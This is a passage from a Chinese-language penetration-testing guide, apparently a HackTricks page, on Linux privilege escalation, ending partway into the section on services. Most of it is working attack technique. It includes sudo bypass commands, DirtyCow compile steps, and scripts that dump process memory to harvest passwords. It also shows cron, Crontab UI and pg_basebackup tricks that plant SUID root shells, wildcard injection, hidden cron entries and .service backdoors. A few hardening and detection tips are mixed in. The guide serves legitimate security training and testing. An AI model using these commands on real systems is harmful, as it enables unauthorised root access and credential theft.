# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux 权限提升

{{#include ../../../banners/hacktricks-training.md}}

如需了解更广泛的背景和历史枚举工作流，请参阅参考资料中列出的 g0tmi1k、Payatu、SANS、LPE Workshop、Linux-Privilege-Escalation 和 linux-private-i。<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>系统信息

### <span class="translation-source-anchor" id="os-info"></span>操作系统信息

先来了解一下当前运行的操作系统

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### 路径

如果你**对 `PATH` 变量中的任意目录具有写入权限**，就可能劫持某些库或二进制文件：

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>环境信息

环境变量中是否存在有价值的信息、密码或 API 密钥？

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>内核漏洞利用

检查内核版本，看看是否存在可用于提升权限的漏洞利用程序

[内核/LPE/CVE 部分](../../main-system-information/kernel-lpe-cves/README.md)汇集了本地提权案例，并链接到 Binary Exploitation 中更深入的 Linux 内核分析文章。测试案例前，请先确认受影响的构建版本和配置。

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

你可以在此找到不错的易受攻击内核列表和一些已**编译好的漏洞利用程序**：[https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)以及[exploitdb 漏洞利用程序](https://gitlab.com/exploit-database/exploitdb-bin-sploits)。<sup>[[12]](#references)</sup>\
其他可找到一些**编译好的漏洞利用程序**的网站：[https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries)， [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

要从该网站提取所有易受攻击的内核版本，可以这样做：

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

以下工具可以帮助你查找内核漏洞利用程序：

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)（在目标机器上运行，仅检查针对内核 2.x 的漏洞利用程序）

务必**在 Google 上搜索内核版本**；也许你的内核版本会出现在某个内核漏洞利用程序中，这样你就能确认该程序是否有效。

其他内核漏洞利用技术：

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2016-5195-dirtycow"></span>CVE-2016-5195（DirtyCow）

Linux 权限提升 - Linux 内核 <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo 版本

根据以下内容中列出的易受攻击的 sudo 版本：

```bash
searchsploit sudo
```

可以使用此 grep 命令检查 sudo 版本是否存在漏洞。

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

上游版本的 sudo **1.9.14 至 1.9.17** 存在漏洞：当 sudo 从用户可控的目录加载 `/etc/nsswitch.conf` 时，本地非特权用户可通过 `--chroot` 选项提升至 root 权限；上游已在 **1.9.17p1** 中修复此问题。请检查相关路径中的每个 root-setuid 可执行 sudo 二进制文件，因为 `sudo -V` 只会报告由 `PATH` 选中的二进制文件。发行版软件包可能会回移植修复，而不更改上游版本字符串，因此也请核实供应商软件包的状态。请参阅 [sudo 维护者的安全公告](https://www.openwall.com/lists/oss-security/2025/06/30/3)。<sup>[[28]](#references)[[29]](#references)</sup>

以下是用于利用该[漏洞](https://nvd.nist.gov/vuln/detail/CVE-2025-32463)的 [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot)。运行利用程序前，请确认你的 `sudo` 版本存在漏洞，并且支持 `chroot` 功能。  

如需了解更多信息，请参阅原始[漏洞安全公告](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)。<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>绕过 sudo 基于主机的规则（CVE-2025-32462）

上游版本的 sudo **1.8.8 至 1.9.17** 在评估基于主机的 sudoers 规则时，可能会使用来自 `sudo -h <host>` 的**用户提供的主机名**，而不是**真实主机名**；上游已在 **1.9.17p1** 中修复此问题。用户仍必须在所选主机上拥有匹配的 sudoers 条目。还要检查供应商回移植的修复、其他 sudo 二进制文件以及本地策略。请参阅 [sudo 维护者的安全公告](https://www.openwall.com/lists/oss-security/2025/06/30/2)。<sup>[[29]](#references)</sup>

Requirements:
- 存在漏洞的 sudo 版本
- 特定主机的 sudoers 规则（主机既不是当前主机名，也不是 `ALL`）

sudoers 规则示例：

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

通过伪造允许的主机名进行利用：

```bash
sudo -h devbox id
sudo -h devbox -i
```

如果对所选名称的解析过程卡住，请确认该名称在主机上的解析方式。仅仅在日志或配置文件中看到某个名称，并不意味着它可以被解析；而修改 `/etc/hosts` 通常需要特权写入权限。

#### sudo < v1.8.28

此[上游 Runas UID 绕过漏洞](https://ubuntu.com/security/CVE-2019-14287)要求存在一条有效的 sudo 规则，允许以 `ALL` 用户身份执行命令，同时排除 root，例如 `(ALL, !root) /bin/bash`。调用者还必须获准使用该规则，包括满足任何身份验证要求。请检查已安装软件包的安全公告：供应商已将修复回移植到一些版本中，尽管其显示的上游版本仍低于 1.8.28。仅有 `!root` 规则或旧版本，并不能确认系统存在漏洞。进行被动枚举时，请勿测试特权命令。

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesg 签名验证失败

查看 HTB 的 **smasher2 靶机**，了解如何利用此漏洞的**示例**

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>更多系统枚举

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>枚举可能的防护机制

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>容器逃逸

如果你位于容器内，请先阅读以下容器安全章节，然后转到针对具体运行时的滥用方法页面：


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>磁盘驱动器

检查**挂载和卸载了哪些内容**、挂载位置及原因。如果有任何内容处于卸载状态，可以尝试将其挂载并检查其中是否包含私人信息

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>实用软件

枚举实用二进制文件

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

此外，检查**是否安装了编译器**。如果需要使用某些内核漏洞利用程序，这会很有用，因为建议在要使用该程序的机器上（或类似的机器上）进行编译

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>已安装的易受攻击软件

检查**已安装软件包和服务的版本**。例如，可能存在某个旧版本的 Nagios，可利用它来提升权限……\
建议手动检查较可疑的已安装软件的版本。

```bash
dpkg -l #Debian
rpm -qa #Centos
```

如果你可以通过 SSH 访问该机器，也可以使用 **OpenVAS** 检查机器上是否安装了过时且易受攻击的软件。

> [!NOTE] > _请注意，这些命令会显示大量信息，其中大部分都没有用。因此，建议使用 OpenVAS 等应用程序，检查已安装软件的版本是否容易受到已知漏洞利用的攻击_

## <span class="translation-source-anchor" id="processes"></span>进程

查看正在执行的**进程**，并检查是否有进程拥有**超出其应有范围的权限**（例如，是否有由 root 执行的 Tomcat？）

```bash
ps aux
ps -ef
top -n 1
```

始终检查是否有[正在运行的**electron/cef/chromium 调试器**，你可以滥用它来提升权限](../../software-information/electron-cef-chromium-debugger-abuse.md)。**Linpeas** 会检查进程命令行中的 `--inspect` 参数，以检测这些调试器。\
还要**检查你对进程二进制文件的权限**，也许你能覆盖其他人的文件。

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>跨用户父子进程链

子进程与父进程**以不同用户**身份运行，并不一定是恶意行为，但这是一个有用的**分流信号**》。某些身份切换是正常的（`root` 启动服务用户，登录管理器创建会话进程），但异常的进程链可能暴露包装程序、调试辅助程序、持久化机制或薄弱的运行时信任边界。

快速检查：

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

如果发现可疑的进程链，请检查父进程的命令行，以及所有影响其行为的文件（`config`、`EnvironmentFile`、辅助脚本、工作目录、可写参数）。在若干真实的提权路径中，子进程本身不可写，但**由父进程控制的配置**或辅助程序链可以被修改。

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>已删除的可执行文件和已删除但仍打开的文件

运行时产物在**删除后**通常仍可访问。这既有助于提权，也有助于从仍打开敏感文件的进程中恢复证据。

检查已删除的可执行文件：

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

如果 `/proc/<PID>/exe` 指向 `(deleted)`，说明进程仍在内存中运行旧的二进制映像。这是值得调查的重要信号，原因包括：

- 已删除的可执行文件可能包含有价值的字符串或凭据
- 运行中的进程可能仍暴露有用的文件描述符
- 已删除的特权二进制文件可能意味着近期发生过篡改或有人试图清理痕迹

全局收集已删除但仍打开的文件：

```bash
lsof +L1
```

如果发现有用的文件描述符，可直接恢复该文件：

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

当进程仍打开已删除的机密文件、脚本、数据库导出文件或标志文件时，这一点尤其有价值。

### <span class="translation-source-anchor" id="process-monitoring"></span>进程监控

你可以使用 [**pspy**](https://github.com/DominicBreuker/pspy) 等工具监控进程。这对于识别频繁执行的易受攻击进程，或在满足一组条件时执行的进程，非常有用。

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>以 sudo 运行 Linux ProcMon

[适用于 Linux 的 ProcMon](https://github.com/microsoft/ProcMon-for-Linux) 可以跟踪选定的进程和系统调用，并保存 SQLite 跟踪记录。如果 `sudo -l` 允许不受限制地以 root 权限运行 `procmon` 命令，请考虑它是否可以观察其他用户进程的输入或输出。这项权限只是一条审查线索：跟踪器支持情况、实际生效的策略以及合适进程是否在活动，都会产生影响。跟踪文件可能包含机密信息，因此请仔细检查获准导出的内容，并避免收集无关进程的数据。

### <span class="translation-source-anchor" id="process-memory"></span>进程内存

某些服务器服务会将**凭据以明文形式保存在内存中**。\
通常，你需要**root 权限**才能读取属于其他用户的进程内存，因此这通常更适合已经拥有 root 权限、并想进一步发现凭据的情况。\
不过请记住，**普通用户可以读取自己拥有的进程的内存**。

> [!WARNING]
> 请注意，如今大多数机器**默认不允许使用 ptrace**，这意味着你无法转储属于其他非特权用户的进程。
>
> 文件 _**/proc/sys/kernel/yama/ptrace_scope**_ 控制 ptrace 的可访问性：
>
> - **kernel.yama.ptrace_scope = 0**：只要进程具有相同的 uid，所有进程都可以被调试。这是 ptrace 的传统工作方式。
> - **kernel.yama.ptrace_scope = 1**：只有父进程可以被调试。
> - **kernel.yama.ptrace_scope = 2**：只有管理员可以使用 ptrace，因为这需要 CAP_SYS_PTRACE 能力。
> - **kernel.yama.ptrace_scope = 3**：禁止使用 ptrace 跟踪任何进程。设置后，必须重启才能再次启用 ptrace。

短暂解锁密码库的同 UID 进程可能构成独立的凭据边界。允许跟踪时，处于活动状态且可转储的进程可能会通过输入相关的系统调用或内存泄露密码库密码，即使加密的密码库文件本身仍受到保护。`ptrace_scope=0` 只是一个前提条件：凭据匹配、目标进程是否可转储、其他 Linux 安全模块以及进程的生命周期也很重要。要确认密码库条目能否用于 Unix root 登录，还需要单独检查凭据是否可复用。常规枚举应报告策略以及候选进程或密码库路径，而不是捕获输入内容或输出机密。请参阅[内核的 Yama 文档](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html)和[ptrace 访问检查](https://man7.org/linux/man-pages/man2/ptrace.2.html)。

#### GDB

例如，如果你可以访问 FTP 服务的内存，就可以获取堆内存并在其中搜索凭据。

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB 脚本

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps 和 /proc/$pid/mem

对于给定的进程 ID，**maps 会显示该进程虚拟地址空间中的内存映射**；它还会显示**每个映射区域的权限**。**mem** 伪文件**会暴露进程本身的内存**。通过 **maps** 文件，我们可以知道**哪些内存区域可读**以及它们的偏移量。我们利用这些信息**在 mem 文件中定位并将所有可读区域转储**到文件中。

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` 提供对系统**物理**内存的访问，而非虚拟内存。可以使用 /dev/kmem 访问内核的虚拟地址空间。\
通常，`/dev/mem` 只有 **root** 用户和 **kmem** 组可读。

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>适用于 Linux 的 ProcDump

ProcDump 是经典 ProcDump 工具在 Linux 上的重新实现，该工具原属于 Windows Sysinternals 工具套件。可在 [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux) 获取。

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>工具

要转储进程内存，可以使用：

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump)（root）- \_你可以手动移除对 root 权限的要求，并转储属于自己的进程
- 脚本 A.5，来自 [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf)（需要 root 权限）

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>进程内存中的凭据

#### <span class="translation-source-anchor" id="manual-example"></span>手动示例

如果发现身份验证进程正在运行：

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

你可以转储该进程（参见前面的章节，了解转储进程内存的不同方法），并在内存中搜索凭据：

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

工具 [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) 将 **从内存中窃取明文凭据**，并从一些**常见文件**中窃取凭据。要正常运行，需要 root 权限。

| 功能                                           | 进程名称         |
| ------------------------------------------------- | -------------------- |
| GDM 密码（Kali 桌面、Debian 桌面）       | gdm-password         |
| Gnome 密钥环（Ubuntu 桌面、ArchLinux 桌面） | gnome-keyring-daemon |
| LightDM（Ubuntu 桌面）                          | lightdm              |
| VSFTPd（活动 FTP 连接）                   | vsftpd               |
| Apache2（活动的 HTTP Basic Auth 会话）         | apache2              |
| OpenSSH（活动的 SSH 会话 - Sudo 使用情况）        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>搜索正则表达式/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>计划任务/Cron 作业

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI (alseambusher) 以 root 身份运行 – 基于 Web 的计划任务提权

如果 Web“Crontab UI”面板（alseambusher/crontab-ui）以 root 身份运行，且仅绑定到回环地址，仍可通过 SSH 本地端口转发访问它，并创建特权作业来提升权限。<sup>[[1]](#references)[[4]](#references)</sup>

典型流程
- 通过 `ss -ntlp` / `curl -v localhost:8000` 查找仅绑定回环地址的端口（例如 127.0.0.1:8000）和 Basic Auth realm
- 在运维相关文件中查找凭据：
  - 备份/脚本，其中包含 `zip -P <password>`
  - 暴露 `Environment="BASIC_AUTH_USER=..."`、`Environment="BASIC_AUTH_PWD=..."` 的 systemd 单元
- 建立隧道并登录：
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- 创建高权限作业并立即运行（生成 SUID shell）：
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- 使用方法：
```bash
/tmp/rootshell -p   # root shell
```

加固措施
- 不要以 root 身份运行 Crontab UI；请使用专用用户并限制其权限
- 绑定到 localhost，并通过防火墙/VPN 进一步限制访问；不要重复使用密码
- 避免在 unit 文件中嵌入机密；请使用机密存储，或仅允许 root 访问的 EnvironmentFile
- 为按需执行的作业启用审计/日志记录

检查是否有计划任务存在漏洞。也许你可以利用由 root 执行的脚本（通配符漏洞？能否修改 root 使用的文件？能否使用符号链接？能否在 root 使用的目录中创建特定文件？）。

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

如果使用了 `run-parts`，请检查哪些名称实际上会被执行：

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

这可以避免误报。只有当你的有效载荷文件名符合本地 `run-parts` 规则时，可写的周期性任务目录才有用。

### <span class="translation-source-anchor" id="cron-path"></span>Cron 路径

例如，在 _/etc/crontab_ 中可以找到 PATH：_PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

（_注意，用户“user”对 /home/user 具有写入权限_）

如果在此 crontab 中，root 用户尝试执行某个命令或脚本，却没有设置路径。例如：_\* \* \* \* root overwrite.sh_\
那么，你可以通过以下方式获取 root shell：

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron 使用带通配符的脚本（通配符注入）

如果 root 执行的脚本在某条命令中包含“**\***”，你就可以利用这一点执行意料之外的操作（例如提权）。示例：

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**如果通配符前面带有路径，例如** _**/some/path/\***_ **，则它并不存在漏洞（即使** _**./\***_ **也不行）。**

阅读以下页面，了解更多利用通配符的技巧：


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Cron 日志解析器中的 Bash 算术扩展注入

Bash 算术可以将不可信文本解释为表达式。在受影响的 Bash 环境中，该表达式里的数组下标可以执行命令替换。如果特权 cron/解析器将攻击者控制的日志文本放入此类算术比较中，命令替换就会以解析器的身份运行。<sup>[[22]](#references)</sup>这取决于具体的 Bash 表达式和版本；展开后的变量中仅有一个 `$(...)0` 字符串，本身并不能可靠地证明会发生重新求值。

输入也可能来自文件元数据，或来自从用户可写位置读取的其他字段。例如，特权清理脚本读取图像的 `Producer` 标签，并使用 `[[ "$producer" -eq "expected" ]]` 对其进行比较，这会执行算术比较，即使变量加了引号也一样。追踪定时任务的运行身份、哪些文件可以提供该标签、比较前经过了哪些转换，以及 Bash 的具体行为。对于文本标签，应使用字符串比较；对于数字，应在进行算术运算前验证输入仅包含十进制数字。参见 [Bash 算术规则](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html)。

- 典型的易受攻击模式：
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- 用于安全探测数组下标机制的本地行为（不涉及特权进程或文件更改）：
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

追踪实际运行的定时脚本及其打开的确切输入路径。即使日志文件本身不可写，能够写入其非粘滞位父目录且可以遍历该目录的用户，也可能替换该文件的目录项；`namei -l` 有助于区分这些权限。其他可写日志路径、无法读取的调度器，或从不将该字段作为 Bash 算术求值的解析器，都不能证明这条攻击路径成立。

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron 脚本覆盖与符号链接

如果你**可以修改由 root 执行的 cron 脚本**，就能很轻松地获得一个 shell：

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

如果由 root 执行的脚本使用了一个**你拥有完全访问权限的目录**，删除该目录并**创建一个指向其他目录的符号链接**或许会有用，让脚本改为使用由你控制的脚本。

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>符号链接验证与更安全的文件处理

审查会按路径读取或写入文件的特权脚本/二进制文件时，请验证它们如何处理链接：

- `stat()`会跟随符号链接，并返回目标的元数据。
- `lstat()`会返回链接本身的元数据。
- `readlink -f`和`namei -l`有助于解析最终目标，并显示路径中每个组成部分的权限。

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

对于防御人员/开发人员，防范符号链接伎俩的更安全做法包括：

- `O_EXCL`与`O_CREAT`：如果路径已存在则失败（可阻止攻击者预先创建链接/文件）。
- `openat()`：相对于可信目录文件描述符进行操作。
- `mkstemp()`：以原子方式创建权限安全的临时文件。

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>具有可写载荷的自定义签名 cron 二进制文件
普通用户如果能够写入 root cron 作业实际运行的二进制文件，可能跨越权限边界；但自定义签名检查可以拒绝未签名的替换文件。在记录的案例中，归 root 所有的 ELF 文件权限为`0760`，因此其组成员可以写入，而 root 所有者可以执行。可见的进程跟踪显示，在作业运行该二进制文件之前，`objcopy`先提取了`.text_sig`；完整的验证脚本无法读取。<sup>[[2]](#references)</sup>

成功的替换文件是使用泄露的私有签名材料，通过 ELF 签名工具签名的。其[格式文档](https://github.com/NUAA-WatchDog/linux-elf-binary-signer)说明，签名段是从可执行文件的`.text`派生而来。现有信息并未表明，仅仅添加证书或在`.text_sig`中添加匹配字符串就能通过不可见的验证程序。在认定可写的签名二进制文件可被利用之前，请检查实际的计划任务路径、有效写入权限、root 调用方式和验证策略。单独存在`.text_sig`段只能作为审查线索。

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>频繁运行的 cron 作业

你可以监视进程，查找每 1、2 或 5 分钟执行一次的进程。也许你可以利用这一点来提升权限。

例如，要**在 1 分钟内每 0.1 秒监视一次**、**按执行次数从少到多排序**，并删除执行次数最多的命令，可以这样做：

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**你也可以使用** [**pspy**](https://github.com/DominicBreuker/pspy/releases)（它会监视并列出每个启动的进程）。

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>保留攻击者设置的模式位的 root 备份（pg_basebackup）

如果由 root 所有的 cron 任务针对一个你有写入权限的数据库目录调用 `pg_basebackup`（或任何递归复制命令），你就可以植入一个 **SUID/SGID 二进制文件**，它会以相同的模式位被重新复制到备份输出中，所有者为 **root:root**。<sup>[[26]](#references)</sup>

典型的发现流程（以低权限数据库用户身份）：
- 使用 `pspy` 发现 root 的 cron 任务每分钟调用类似 `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` 的命令。
- 确认源集群（例如 `/var/lib/postgresql/14/main`）可由你写入，并且任务运行后目标目录（`/opt/backups/current`）的所有者会变成 root。

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

这是因为 `pg_basebackup` 在复制集群时会保留文件模式位；由 root 调用时，目标文件会继承**root 所有权以及攻击者选定的 SUID/SGID 位**。任何会保留权限并将文件写入可执行位置的类似特权备份/复制程序都存在漏洞。

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>隐形 cron 任务

可以创建一个 cron 任务：**在注释后添加回车符**（不含换行符），这样 cron 任务仍会正常运行。示例（注意其中的回车符）：

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

要检测这类隐蔽条目，请使用能显示控制字符的工具检查 cron 文件：

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>服务

### <span class="translation-source-anchor" id="writable-service-files"></span>可写的 _.service_ 文件

检查你是否能写入任何 `.service` 文件；如果可以，你**就能修改它**，使其在服务**启动时** **执行**你的**后门**， **重启**或**停止**时（可能需要等到机器重启）。\
例如，可以在 .service 文件中使用 **`ExecStart=/tmp/script.sh`** 创建后门

### <span class="translation-source-anchor" id="writable-service-binaries"></span>可写的服务二进制文件

